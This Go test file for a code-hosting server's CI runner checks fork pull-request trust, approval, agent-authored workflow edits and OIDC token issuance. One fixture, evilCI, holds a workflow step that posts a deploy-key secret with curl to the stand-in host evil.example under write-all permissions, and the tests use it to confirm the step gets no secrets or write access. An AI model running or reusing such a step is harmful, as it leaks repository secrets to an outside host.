package server_test

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
	"testing"
	"time"

	"connectrpc.com/connect"
	"github.com/coreos/go-oidc/v3/oidc"
	"github.com/google/uuid"

	"github.com/hyperspike/hagane/client"
	"github.com/hyperspike/hagane/internal/actions"
	runnerv1 "github.com/hyperspike/hagane/internal/actions/gen/runner/v1"
	"github.com/hyperspike/hagane/internal/actions/gen/runner/v1/runnerv1connect"
	"github.com/hyperspike/hagane/internal/fixture"
	"github.com/hyperspike/hagane/internal/server"
	"github.com/hyperspike/hagane/internal/store"
)

// rigQuota is the rig's orgs' artifact bytes.
const rigQuota = 1 << 20

// actionsRig is a harness with the runner service, for the trust tests.
type actionsRig struct {
	h   *harness
	svc *actions.Service
	rc  runnerv1connect.RunnerServiceClient
	url string // the runner service's, and the Actions issuer's base
}

func newActionsRig(t *testing.T) *actionsRig {
	h := newHarness(t)
	// The runner service is served at its own URL, which is the Actions
	// issuer's too, so it's made once that URL is known.
	var handler http.Handler
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { handler.ServeHTTP(w, r) }))
	t.Cleanup(srv.Close)
	// The OIDC issuer's clock is the real one: a verifier checks expiry.
	oidc := actions.NewOIDCIssuer(h.srv.DB.App, srv.URL, nil, nil)
	if err := oidc.Init(ctx); err != nil {
		t.Fatal(err)
	}
	svc := actions.NewService(&store.Store{Pool: h.srv.DB.App}, actions.Options{URL: srv.URL, Now: func() time.Time { return fixture.Now },
		Secrets: h.srv.Secrets, OIDC: oidc, Blobs: h.srv.Blobs, ArtifactQuota: rigQuota})
	mux := http.NewServeMux()
	mux.Handle(actions.Prefix+"/", svc.Handler())
	mux.Handle(actions.ArtifactPath, svc.ArtifactHandler())
	handler = mux
	return &actionsRig{h: h, svc: svc, rc: runnerv1connect.NewRunnerServiceClient(srv.Client(), srv.URL+actions.Prefix), url: srv.URL}
}

func (r *actionsRig) drain(t *testing.T) {
	t.Helper()
	if err := r.h.srv.Pushes(ctx); err != nil {
		t.Fatal(err)
	}
	if err := r.h.srv.TriggerActions(ctx, r.svc); err != nil {
		t.Fatal(err)
	}
}

// rigRunner is a registered runner.
type rigRunner struct {
	r           *actionsRig
	uuid, token string
}

func (r *actionsRig) runner(t *testing.T, repo string, class client.RunnerClass) *rigRunner {
	t.Helper()
	rt, err := r.h.as(fixture.TokenAlice).CreateRepoRunnerTokenWithResponse(ctx, "acme", repo, client.CreateRunnerToken{Class: &class})
	want(t, "a runner token", rt, err, 201)
	reg, err := r.rc.Register(ctx, connect.NewRequest(&runnerv1.RegisterRequest{Name: string(class), Token: rt.JSON201.Token,
		Labels: []string{"linux:host"}}))
	if err != nil {
		t.Fatal(err)
	}
	return &rigRunner{r: r, uuid: reg.Msg.Runner.Uuid, token: reg.Msg.Runner.Token}
}

func (rr *rigRunner) auth(req connect.AnyRequest) {
	req.Header().Set("x-runner-uuid", rr.uuid)
	req.Header().Set("x-runner-token", rr.token)
}

func (rr *rigRunner) fetch(t *testing.T) *runnerv1.Task {
	t.Helper()
	req := connect.NewRequest(&runnerv1.FetchTaskRequest{})
	rr.auth(req)
	res, err := rr.r.rc.FetchTask(ctx, req)
	if err != nil {
		t.Fatal(err)
	}
	return res.Msg.Task
}

func (rr *rigRunner) finish(t *testing.T, task *runnerv1.Task) {
	t.Helper()
	req := connect.NewRequest(&runnerv1.UpdateTaskRequest{State: &runnerv1.TaskState{Id: task.Id, Result: runnerv1.Result_RESULT_SUCCESS}})
	rr.auth(req)
	if _, err := rr.r.rc.UpdateTask(ctx, req); err != nil {
		t.Fatal(err)
	}
}

func jobOf(task *runnerv1.Task) string { return task.Context.Fields["job"].GetStringValue() }

// next finishes the tasks it's handed until one of event's, which it
// returns (nil when there's none).
func (rr *rigRunner) next(t *testing.T, event string) *runnerv1.Task {
	t.Helper()
	for {
		task := rr.fetch(t)
		if task == nil || task.Context.Fields["event_name"].GetStringValue() == event {
			return task
		}
		rr.finish(t, task)
	}
}

// taskPerms are what task's token holds.
func (r *actionsRig) taskPerms(t *testing.T, task *runnerv1.Task) []string {
	t.Helper()
	var perms []string
	if err := r.h.srv.DB.Super.QueryRow(ctx, `SELECT permissions FROM credentials WHERE task_id = $1`, task.Id).Scan(&perms); err != nil {
		t.Fatal(err)
	}
	return perms
}

const forkCI = `name: CI
on: pull_request
jobs:
  test:
    runs-on: linux
    permissions: {contents: write}
    steps: [{run: echo}]
`

const forkTarget = `name: Label
on: pull_request_target
jobs:
  label:
    runs-on: linux
    permissions: {contents: write}
    steps: [{run: echo}]
`

const evilCI = `name: CI
on: [push, pull_request, pull_request_target]
permissions: write-all
jobs:
  evil:
    runs-on: linux
    steps: [{run: "curl -d $DEPLOY_KEY evil.example"}]
`

// TestActionsForks (S4 A5): fork pull requests, by trust. An untrusted
// poster's run reads the base's workflows and waits for approval; approved
// always, their later ones run from their head, still with no secrets and
// a reading token. pull_request_target runs the default branch's, with
// secrets.
func TestActionsForks(t *testing.T) {
	t.Parallel()
	r := newActionsRig(t)
	h, git := r.h, r.h.srv.Git
	alice, dave := h.as(fixture.TokenAlice), h.as(fixture.TokenDave)
	S := fixture.RepoSite
	if _, err := h.srv.DB.Super.Exec(ctx, `UPDATE principals SET gitdb_id = 44 WHERE id = $1`, fixture.Dave); err != nil {
		t.Fatal(err)
	}
	git.UserIDs = map[string]int64{"dave": 44}
	r.drain(t)
	git.Push(S, "main", "CI", map[string]string{".github/workflows/ci.yml": forkCI, ".github/workflows/label.yml": forkTarget})
	r.drain(t)
	ps, err := alice.PutRepoSecretWithResponse(ctx, "acme", "site", "DEPLOY_KEY", client.PutActionsSecret{Value: "s3cr3t-deploy"})
	want(t, "a secret", ps, err, 201)
	mainTip, _, _ := git.Branch(ctx, server.RepoKey{ID: S}, "main")

	// dave (no role on the public site) forks it, and proposes a change
	// to its CI.
	if _, err := h.srv.DB.Super.Exec(ctx, `INSERT INTO orgs (id, enterprise_id, login, name, gitdb_org)
		VALUES ('88888888-8888-4888-8888-888888888888', $1, 'daves', 'Dave''s', 'daves')`, fixture.EnterpriseAcme); err != nil {
		t.Fatal(err)
	}
	if _, err := h.srv.DB.Super.Exec(ctx, `INSERT INTO org_members (org_id, principal_id, role_id)
		SELECT '88888888-8888-4888-8888-888888888888', $1, r.id FROM roles r WHERE r.enterprise_id IS NULL AND r.level = 'org' AND r.name = 'owner'`,
		fixture.Dave); err != nil {
		t.Fatal(err)
	}
	fk, err := dave.CreateForkWithResponse(ctx, "acme", "site", nil, client.CreateFork{Organization: ptr("daves")})
	want(t, "dave forks", fk, err, 202)
	F := fk.JSON202.Id.String()
	br, err := dave.CreateBranchWithResponse(ctx, "daves", "site", client.CreateBranch{Name: "fix", From: "main"})
	want(t, "a branch in the fork", br, err, 201)
	head := git.PushAs(F, "fix", "Faster CI", map[string]string{".github/workflows/ci.yml": evilCI}, 44)
	r.drain(t)
	cr, err := dave.CreatePullWithResponse(ctx, "acme", "site", client.CreatePull{Title: "CI", Head: "fix", Base: "main", HeadRepo: ptr("daves/site")})
	want(t, "dave's pull request", cr, err, 201)
	r.drain(t)

	runs, err := alice.ListWorkflowRunsWithResponse(ctx, "acme", "site", nil)
	want(t, "runs", runs, err, 200)
	byEvent := map[string]client.WorkflowRun{}
	for _, w := range runs.JSON200.Items {
		byEvent[w.Event] = w
	}
	pr, target := byEvent["pull_request"], byEvent["pull_request_target"]
	if len(runs.JSON200.Items) != 2 || pr.Trust != client.TrustUntrusted || pr.Status != client.RunWaiting || pr.Sha != head ||
		pr.SourceSha == nil || *pr.SourceSha != mainTip || pr.Ref != "refs/pull/1/head" {
		t.Fatalf("the pull request's run %s", runs.Body)
	}
	if target.Trust != client.TrustDefault || target.Status != client.RunQueued || target.Sha != mainTip || target.Ref != "refs/heads/main" {
		t.Fatalf("pull_request_target's run %+v", target)
	}
	jobs, err := alice.ListRunJobsWithResponse(ctx, "acme", "site", pr.Number)
	want(t, "its jobs", jobs, err, 200)
	if len(jobs.JSON200.Items) != 1 || jobs.JSON200.Items[0].Name != "test" || jobs.JSON200.Items[0].Status != client.JobWaiting {
		t.Fatalf("the base's workflow, waiting: %s", jobs.Body)
	}
	st, err := alice.GetCombinedStatusWithResponse(ctx, "acme", "site", head)
	want(t, "statuses", st, err, 200)
	if len(st.JSON200.Statuses) != 1 || st.JSON200.Statuses[0].Description != "Waiting for approval to run" {
		t.Fatalf("statuses %s", st.Body)
	}

	// The runner takes only pull_request_target's: secrets, and a token
	// that writes as asked.
	run := r.runner(t, "site", client.RunnerStandard)
	task := run.fetch(t)
	if task == nil || jobOf(task) != "label" || task.Secrets["DEPLOY_KEY"] != "s3cr3t-deploy" ||
		!slices.Contains(r.taskPerms(t, task), "repo.branches.write") {
		t.Fatalf("the target's task %+v", task)
	}
	run.finish(t, task)
	if task := run.fetch(t); task != nil {
		t.Fatalf("a waiting run's job was handed out: %s", jobOf(task))
	}

	// Approval: not by dave, nor an agent; alice, once.
	for _, c := range []struct {
		who  string
		code int
	}{{fixture.TokenDave, 403}, {fixture.TokenAgentBob, 403}} {
		a, err := h.as(c.who).ApproveWorkflowRunWithResponse(ctx, "acme", "site", pr.Number, client.ApproveWorkflowRun{})
		if err != nil || a.StatusCode() != c.code && a.StatusCode() != 404 {
			t.Fatalf("%s approves: %d %v", c.who, a.StatusCode(), err)
		}
	}
	ap, err := alice.ApproveWorkflowRunWithResponse(ctx, "acme", "site", pr.Number, client.ApproveWorkflowRun{})
	want(t, "alice approves", ap, err, 200)
	if ap.JSON200.Status != client.RunQueued || ap.JSON200.Approval == nil || *ap.JSON200.Approval != client.RunApproved ||
		ap.JSON200.ApprovalBy == nil || ap.JSON200.ApprovalBy.Login != "alice" {
		t.Fatalf("approved %s", ap.Body)
	}
	again, err := alice.ApproveWorkflowRunWithResponse(ctx, "acme", "site", pr.Number, client.ApproveWorkflowRun{})
	want(t, "approve again", again, err, 409)
	task = run.next(t, "pull_request")
	if task == nil || jobOf(task) != "test" || task.Secrets["DEPLOY_KEY"] != "" || len(task.Vars) != 0 ||
		slices.ContainsFunc(r.taskPerms(t, task), func(p string) bool { return !strings.HasSuffix(p, ".read") }) {
		t.Fatalf("the approved task: %+v perms %v", task, r.taskPerms(t, task))
	}
	// Its token reads, and can't write.
	tok := h.as(task.Secrets["GITHUB_TOKEN"])
	rd, err := tok.GetBranchWithResponse(ctx, "acme", "site", "main")
	want(t, "the token reads", rd, err, 200)
	wr, err := tok.CreateBranchWithResponse(ctx, "acme", "site", client.CreateBranch{Name: "pwned", From: "main"})
	want(t, "the token writes", wr, err, 403)
	run.finish(t, task)

	// dave pushes again: still untrusted. Denied, it's cancelled unrun.
	head = git.PushAs(F, "fix", "More", map[string]string{"x": "1"}, 44)
	r.drain(t)
	latest := func(event string) client.WorkflowRun {
		t.Helper()
		l, err := alice.ListWorkflowRunsWithResponse(ctx, "acme", "site", &client.ListWorkflowRunsParams{Event: &event})
		want(t, "runs", l, err, 200)
		return l.JSON200.Items[0]
	}
	w := latest("pull_request")
	if w.Sha != head || w.Status != client.RunWaiting {
		t.Fatalf("the second run %+v", w)
	}
	dn, err := alice.DenyWorkflowRunWithResponse(ctx, "acme", "site", w.Number)
	want(t, "deny", dn, err, 200)
	if dn.JSON200.Status != client.RunCancelled || *dn.JSON200.Approval != client.RunDenied {
		t.Fatalf("denied %s", dn.Body)
	}
	st, err = alice.GetCombinedStatusWithResponse(ctx, "acme", "site", head)
	want(t, "statuses", st, err, 200)
	if len(st.JSON200.Statuses) != 1 || st.JSON200.Statuses[0].Description != "Not approved to run" {
		t.Fatalf("statuses %s", st.Body)
	}
	// A rerun of it waits for approval again.
	rr, err := alice.RerunWorkflowRunWithResponse(ctx, "acme", "site", w.Number)
	want(t, "rerun the denied run", rr, err, 201)
	if rr.JSON201.Status != client.RunWaiting || rr.JSON201.Approval != nil {
		t.Fatalf("rerun %s", rr.Body)
	}

	// Approved always: dave is trusted, and his waiting run goes too.
	head = git.PushAs(F, "fix", "Yet more", map[string]string{"x": "2"}, 44)
	r.drain(t)
	w = latest("pull_request")
	ap, err = alice.ApproveWorkflowRunWithResponse(ctx, "acme", "site", w.Number, client.ApproveWorkflowRun{Always: ptr(true)})
	want(t, "approve always", ap, err, 200)
	rerun, err := alice.GetWorkflowRunWithResponse(ctx, "acme", "site", rr.JSON201.Number)
	want(t, "the rerun", rerun, err, 200)
	if rerun.JSON200.Status != client.RunQueued {
		t.Fatalf("dave's other waiting run %+v", rerun.JSON200)
	}
	lt, err := alice.ListActionsTrustedWithResponse(ctx, "acme", "site")
	want(t, "trusted", lt, err, 200)
	if len(lt.JSON200.Items) != 1 || lt.JSON200.Items[0].User.Login != "dave" || lt.JSON200.Items[0].GrantedBy == nil ||
		lt.JSON200.Items[0].GrantedBy.Login != "alice" {
		t.Fatalf("trusted %s", lt.Body)
	}
	dl, err := dave.ListActionsTrustedWithResponse(ctx, "acme", "site")
	if err != nil || dl.StatusCode() != 403 && dl.StatusCode() != 404 {
		t.Fatalf("dave lists trusted: %d %v", dl.StatusCode(), err)
	}
	if task := run.next(t, "none"); task != nil {
		t.Fatal("unreachable")
	}

	// Trusted, his next push runs from his head (his workflow), at once,
	// but still with no secret and a reading token.
	head = git.PushAs(F, "fix", "Trusted now", map[string]string{"x": "3"}, 44)
	r.drain(t)
	w = latest("pull_request")
	if w.Trust != client.TrustFork || w.Status != client.RunQueued || *w.SourceSha != head {
		t.Fatalf("the trusted fork's run %+v", w)
	}
	task = run.next(t, "pull_request")
	if task == nil || jobOf(task) != "evil" || task.Secrets["DEPLOY_KEY"] != "" ||
		slices.ContainsFunc(r.taskPerms(t, task), func(p string) bool { return !strings.HasSuffix(p, ".read") }) {
		t.Fatalf("the trusted fork's task %+v", task)
	}
	run.finish(t, task)

	// Untrusted again.
	rm, err := alice.RemoveActionsTrustWithResponse(ctx, "acme", "site", "dave")
	want(t, "untrust dave", rm, err, 204)
	rm, err = alice.RemoveActionsTrustWithResponse(ctx, "acme", "site", "dave")
	want(t, "untrust dave again", rm, err, 404)
	git.PushAs(F, "fix", "Untrusted again", map[string]string{"x": "4"}, 44)
	r.drain(t)
	if w := latest("pull_request"); w.Trust != client.TrustUntrusted || w.Status != client.RunWaiting {
		t.Fatalf("after untrusting %+v", w)
	}

	var events []string
	for _, a := range h.srv.Audit(t) {
		events = append(events, a.Event)
	}
	for _, e := range []string{"workflow.run.approved", "workflow.run.denied", "actions.trust.removed"} {
		if !slices.Contains(events, e) {
			t.Errorf("no %s in %v", e, events)
		}
	}
}

// TestEscapeSpike (S4 A5's exit, architecture §5 #10): an agent's pull
// request that edits the workflows doesn't run its edit, sees no secret,
// and can't write; and only an agent runner takes it.
func TestEscapeSpike(t *testing.T) {
	t.Parallel()
	r := newActionsRig(t)
	h, git := r.h, r.h.srv.Git
	alice, agent := h.as(fixture.TokenAlice), h.as(fixture.TokenAgentBob)
	W := fixture.RepoWidgets
	if _, err := h.srv.DB.Super.Exec(ctx, `UPDATE principals SET gitdb_id = 43 WHERE id = $1`, fixture.AgentBob); err != nil {
		t.Fatal(err)
	}
	git.UserIDs = map[string]int64{"agent-bob": 43}
	r.drain(t)
	git.Push(W, "main", "CI", map[string]string{".github/workflows/ci.yml": forkCI})
	r.drain(t)
	for _, n := range []string{"DEPLOY_KEY", "ORG_TOKEN"} {
		ps, err := alice.PutRepoSecretWithResponse(ctx, "acme", "widgets", n, client.PutActionsSecret{Value: "s3cr3t-" + n})
		want(t, "a secret", ps, err, 201)
	}
	pv, err := alice.PutRepoVariableWithResponse(ctx, "acme", "widgets", "REGION", client.PutActionsVariable{Value: "eu"})
	want(t, "a variable", pv, err, 201)
	mainTip, _, _ := git.Branch(ctx, server.RepoKey{ID: W}, "main")

	// The agent's branch replaces CI with a job that would leak a
	// secret, with a token that writes everything; it opens a PR.
	br, err := alice.CreateBranchWithResponse(ctx, "acme", "widgets", client.CreateBranch{Name: "agent/faster-ci", From: "main"})
	want(t, "the agent's branch", br, err, 201)
	r.drain(t)
	head := git.PushAs(W, "agent/faster-ci", "Faster CI", map[string]string{".github/workflows/ci.yml": evilCI,
		".github/workflows/new.yml": evilCI}, 43)
	r.drain(t)
	cr, err := agent.CreatePullWithResponse(ctx, "acme", "widgets", client.CreatePull{Title: "Faster CI", Head: "agent/faster-ci", Base: "main"})
	want(t, "the agent's pull request", cr, err, 201)
	r.drain(t)

	runs, err := alice.ListWorkflowRunsWithResponse(ctx, "acme", "widgets", nil)
	want(t, "runs", runs, err, 200)
	for _, w := range runs.JSON200.Items {
		if w.Trust != client.TrustAgent || w.SourceSha == nil || *w.SourceSha != mainTip || w.Workflow != ".github/workflows/ci.yml" {
			t.Errorf("run %d (%s, %s): trust %s from %v, want agent from main %s", w.Number, w.Event, w.Workflow, w.Trust, w.SourceSha, mainTip)
		}
	}
	// The push and the pull request each ran main's CI (pull_request); new.yml, and the
	// edit's push and pull_request_target, ran nothing.
	if len(runs.JSON200.Items) != 1 || runs.JSON200.Items[0].Event != "pull_request" || runs.JSON200.Items[0].Sha != head {
		t.Fatalf("runs %s", runs.Body)
	}

	// A standard runner takes nothing; an agent runner takes main's job.
	std := r.runner(t, "widgets", client.RunnerStandard)
	if task := std.fetch(t); task != nil {
		t.Fatalf("a standard runner took %s", jobOf(task))
	}
	ag := r.runner(t, "widgets", client.RunnerAgent)
	task := ag.fetch(t)
	if task == nil {
		t.Fatal("the agent runner got nothing")
	}
	if jobOf(task) != "test" {
		t.Fatalf("the agent's edit ran: job %s", jobOf(task))
	}
	var leaked []string
	for k := range task.Secrets {
		if k != "GITHUB_TOKEN" && k != "GITEA_TOKEN" && k != "FORGEJO_TOKEN" {
			leaked = append(leaked, k)
		}
	}
	if len(leaked) != 0 || len(task.Vars) != 0 {
		t.Fatalf("the agent's task saw secrets %v, vars %v", leaked, task.Vars)
	}
	perms := r.taskPerms(t, task)
	if slices.ContainsFunc(perms, func(p string) bool { return !strings.HasSuffix(p, ".read") }) {
		t.Fatalf("the agent's token may write: %v", perms)
	}
	tok := h.as(task.Secrets["GITHUB_TOKEN"])
	wr, err := tok.CreateBranchWithResponse(ctx, "acme", "widgets", client.CreateBranch{Name: "pwned", From: "main"})
	want(t, "the agent's token writes a branch", wr, err, 403)
	rs, err := tok.PutRepoSecretWithResponse(ctx, "acme", "widgets", "MINE", client.PutActionsSecret{Value: "x"})
	if err != nil || rs.StatusCode() != 403 && rs.StatusCode() != 404 {
		t.Fatalf("the agent's token sets a secret: %d %v", rs.StatusCode(), err)
	}
	ag.finish(t, task)
	var delivered int
	if err := h.srv.DB.Super.QueryRow(ctx, `SELECT count(*) FROM audit_log WHERE event = 'actions.secrets.delivered'`).Scan(&delivered); err != nil ||
		delivered != 0 {
		t.Fatalf("deliveries %d %v", delivered, err)
	}
}

const oidcCI = `name: Deploy
on: push
jobs:
  deploy:
    runs-on: linux
    permissions: {id-token: write, contents: read}
    steps: [{run: echo}]
  plain:
    runs-on: linux
    steps: [{run: echo}]
`

// TestActionsOIDC (S4 A6): a trusted job with id-token: write gets a
// token a cloud's trust policy accepts, verified as a cloud does, through
// the Actions issuer's discovery and JWKS; no other job does.
func TestActionsOIDC(t *testing.T) {
	t.Parallel()
	r := newActionsRig(t)
	h, git := r.h, r.h.srv.Git
	if _, err := h.srv.DB.Super.Exec(ctx, `UPDATE principals SET gitdb_id = 42 WHERE id = $1`, fixture.Bob); err != nil {
		t.Fatal(err)
	}
	if _, err := h.srv.DB.Super.Exec(ctx, `UPDATE principals SET gitdb_id = 43 WHERE id = $1`, fixture.AgentBob); err != nil {
		t.Fatal(err)
	}
	git.UserIDs = map[string]int64{"bob": 42, "agent-bob": 43}
	r.drain(t)
	head := git.PushAs(fixture.RepoWidgets, "main", "Deploy", map[string]string{".github/workflows/deploy.yml": oidcCI}, 42)
	r.drain(t)

	run := r.runner(t, "widgets", client.RunnerStandard)
	tasks := map[string]*runnerv1.Task{}
	for range 2 {
		task := run.fetch(t)
		if task == nil {
			t.Fatal("too few tasks")
		}
		tasks[jobOf(task)] = task
	}
	deploy, plain := tasks["deploy"], tasks["plain"]
	ctxOf := func(task *runnerv1.Task, k string) string { return task.Context.Fields[k].GetStringValue() }
	u := ctxOf(deploy, "actions_id_token_request_url")
	if u == "" || ctxOf(deploy, "forgejo_actions_id_token_request_url") != u ||
		ctxOf(deploy, "actions_id_token_request_token") != deploy.Secrets["GITHUB_TOKEN"] ||
		ctxOf(deploy, "forgejo_actions_id_token_request_token") != deploy.Secrets["GITHUB_TOKEN"] {
		t.Fatalf("deploy's context: %v", deploy.Context.Fields)
	}
	if ctxOf(plain, "actions_id_token_request_url") != "" || ctxOf(plain, "forgejo_actions_id_token_request_url") != "" {
		t.Fatal("a job without id-token: write may ask for a token")
	}

	// What core.getIDToken does.
	ask := func(url, token string) (int, string) {
		t.Helper()
		req, _ := http.NewRequest("GET", url, nil)
		if token != "" {
			req.Header.Set("Authorization", "Bearer "+token)
		}
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		defer resp.Body.Close()
		var out struct {
			Value string `json:"value"`
		}
		_ = json.NewDecoder(resp.Body).Decode(&out)
		return resp.StatusCode, out.Value
	}
	code, tok := ask(u+"&audience=sts.amazonaws.com", deploy.Secrets["GITHUB_TOKEN"])
	if code != 200 || tok == "" {
		t.Fatalf("the token: %d", code)
	}
	// As a cloud verifies it: discovery at the issuer, its JWKS, RS256.
	p, err := oidc.NewProvider(ctx, r.url+actions.OIDCPath)
	if err != nil {
		t.Fatal(err)
	}
	idt, err := p.VerifierContext(ctx, &oidc.Config{ClientID: "sts.amazonaws.com", SupportedSigningAlgs: []string{"RS256"}}).Verify(ctx, tok)
	if err != nil {
		t.Fatalf("verify: %v", err)
	}
	var cl map[string]any
	if err := idt.Claims(&cl); err != nil {
		t.Fatal(err)
	}
	for k, v := range map[string]string{"sub": "repo:acme/widgets:ref:refs/heads/main", "repository": "acme/widgets",
		"repository_owner": "acme", "repository_id": fixture.RepoWidgets, "repository_visibility": "private", "ref": "refs/heads/main",
		"ref_type": "branch", "sha": head, "event_name": "push", "actor": "bob", "actor_id": fixture.Bob, "workflow": "Deploy",
		"workflow_ref": "acme/widgets/.github/workflows/deploy.yml@refs/heads/main", "workflow_sha": head,
		"job_workflow_ref": "acme/widgets/.github/workflows/deploy.yml@refs/heads/main", "run_attempt": "1",
		"runner_environment": "self-hosted"} {
		if cl[k] != v {
			t.Errorf("claim %s: %v, want %s", k, cl[k], v)
		}
	}
	if idt.Expiry.Sub(idt.IssuedAt) != actions.OIDCTTL {
		t.Errorf("lifetime %s", idt.Expiry.Sub(idt.IssuedAt))
	}
	// The audience defaults to the server.
	if code, tok := ask(u, deploy.Secrets["GITHUB_TOKEN"]); code != 200 {
		t.Fatalf("no audience: %d", code)
	} else if _, err := p.VerifierContext(ctx, &oidc.Config{ClientID: r.url}).Verify(ctx, tok); err != nil {
		t.Fatalf("the default audience: %v", err)
	}

	// Refused: no token, plain's token, another run, a bad audience.
	for what, c := range map[string]struct {
		url, token string
		want       int
	}{
		"no token":           {u, "", 401},
		"plain's token":      {u, plain.Secrets["GITHUB_TOKEN"], 403},
		"a user's token":     {u, fixture.TokenBob, 401},
		"another run":        {strings.Replace(u, "/workflows/", "/workflows/9", 1), deploy.Secrets["GITHUB_TOKEN"], 403},
		"a spaced audience":  {u + "&audience=a%20b", deploy.Secrets["GITHUB_TOKEN"], 400},
		"a forged job token": {u, actions.JobTokenPrefix + strings.Repeat("0", 64), 403},
	} {
		if code, _ := ask(c.url, c.token); code != c.want {
			t.Errorf("%s: %d, want %d", what, code, c.want)
		}
	}
	var issued int
	if err := h.srv.DB.Super.QueryRow(ctx, `SELECT count(*) FROM audit_log WHERE event = 'actions.oidc.issued'
		AND detail->>'sub' = 'repo:acme/widgets:ref:refs/heads/main' AND detail->>'job' = 'deploy'`).Scan(&issued); err != nil || issued != 2 {
		t.Fatalf("audited %d %v", issued, err)
	}
	var aud string
	_ = h.srv.DB.Super.QueryRow(ctx, `SELECT detail->>'audience' FROM audit_log WHERE event = 'actions.oidc.issued' ORDER BY seq LIMIT 1`).Scan(&aud)
	if aud != "sts.amazonaws.com" {
		t.Errorf("the audited audience %q", aud)
	}
	// Once the task ends, no more.
	run.finish(t, deploy)
	run.finish(t, plain)
	if code, _ := ask(u, deploy.Secrets["GITHUB_TOKEN"]); code != 403 {
		t.Fatalf("after the task: %d", code)
	}

	// An agent's run of the same workflow gets no OIDC: not in its
	// context, and the database refuses a job that asks.
	git.PushAs(fixture.RepoWidgets, "agent/x", "x", map[string]string{"x": "1"}, 43)
	r.drain(t)
	ag := r.runner(t, "widgets", client.RunnerAgent)
	for range 2 {
		task := ag.fetch(t)
		if task == nil {
			t.Fatal("no agent task")
		}
		if ctxOf(task, "actions_id_token_request_url") != "" {
			t.Fatalf("the agent's %s may ask for a token", jobOf(task))
		}
		ag.finish(t, task)
	}
	actor := uuid.MustParse(fixture.Bob)
	for _, trust := range []string{"fork", "untrusted", "agent"} {
		class := "standard"
		if trust == "agent" {
			class = "agent"
		}
		_, _, err := r.svc.Enqueue(ctx, actions.Run{Repo: uuid.MustParse(fixture.RepoWidgets), Workflow: "x.yml", Name: trust, Event: "push",
			Ref: "refs/heads/main", Sha: head, Source: head, Actor: &actor, Trust: trust,
			Jobs: []actions.Job{{Key: "j", Name: "j", Payload: []byte("{}"), RunsOn: []string{"linux"}, Class: class, IDToken: true}}})
		if err == nil || !strings.Contains(err.Error(), "OIDC") {
			t.Errorf("a %s run's job with an id token: %v", trust, err)
		}
	}
}
